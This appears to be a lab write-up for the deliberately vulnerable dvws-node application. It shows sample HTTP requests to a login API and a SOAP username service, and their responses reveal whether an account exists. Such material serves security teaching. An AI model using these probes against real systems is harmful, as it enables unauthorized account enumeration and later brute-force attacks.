### Introduction

Username enumeration is an reconnaissance attack activity in which an attacker tries to retrieve valid usernames from a API/application which can be used to conduct a brute force attack. Areas within an application most vulnerable to this type of attack are login pages, registration pages or password reset pages.


### Details

Multiple areas within dvws-node allows enumeration of usernames.

1. Login API

```
POST /api/v2/login HTTP/1.1
Host: dvws.local
Content-Length: 28
Accept: application/json, text/plain, */*
User-Agent: Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/85.0.4164.0 Safari/537.36 autochrome/red
Content-Type: application/x-www-form-urlencoded
Origin: http://dvws.local
Referer: http://dvws.local/
Accept-Encoding: gzip, deflate
Accept-Language: en-GB,en-US;q=0.9,en;q=0.8
Connection: close

username=foobar&password=XXX
```

```
HTTP/1.1 401 Unauthorized
X-Powered-By: Express
Access-Control-Allow-Origin: http://dvws.local
Vary: Origin
Access-Control-Allow-Credentials: true
Cache-Control: no-store, no-cache, must-revalidate, private
Authorization: Bearer undefined
Content-Type: application/json; charset=utf-8
Content-Length: 45
ETag: W/"2d-8dkTbWff7MMX0+KzpMkboHE3QBA"
Date: Fri, 05 Jun 2020 23:52:50 GMT
Connection: close

{"status":401,"error":"Authentication error"}
```

2. XML-RPC Service

```
POST /dvwsuserservice/ HTTP/1.1
User-Agent: Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/85.0.4164.0 Safari/537.36 autochrome/red
Connection: close
SOAPAction: Username
Content-Type: text/xml;charset=UTF-8
Host: dvws.local
Content-Length: 469

<soapenv:Envelope xmlns:xsi="http://www.w3.org/2001/XMLSchema-instance" xmlns:xsd="http://www.w3.org/2001/XMLSchema" xmlns:soapenv="http://schemas.xmlsoap.org/soap/envelope/" xmlns:urn="urn:examples:usernameservice">
   <soapenv:Header/>
   <soapenv:Body>
      <urn:Username soapenv:encodingStyle="http://schemas.xmlsoap.org/soap/encoding/">
         <username xsi:type="xsd:string">foobar</username>
      </urn:Username>
   </soapenv:Body>
</soapenv:Envelope>
```
```
HTTP/1.1 200 OK
X-Powered-By: Express
Content-Type: application/xml; charset=utf-8
Content-Length: 533
ETag: W/"215-4nRSSCqxxAg/myMHLU8p7f/9Ezo"
Date: Fri, 05 Jun 2020 23:54:38 GMT
Connection: close

<?xml version="1.0" encoding="UTF-8" standalone="yes"?>
<soapenv:Envelope xmlns:xsi="http://www.w3.org/2001/XMLSchema-instance" xmlns:xsd="http://www.w3.org/2001/XMLSchema" xmlns:soapenv="http://schemas.xmlsoap.org/soap/envelope/" xmlns:urn="urn:examples:helloservice">
  <soapenv:Header/>
  <soapenv:Body>
    <urn:UsernameResponse soapenv:encodingStyle="http://schemas.xmlsoap.org/soap/encoding/">
      <username xsi:type="xsd:string">User Exists:foobar</username>
    </urn:UsernameResponse>
  </soapenv:Body>
</soapenv:Envelope>
```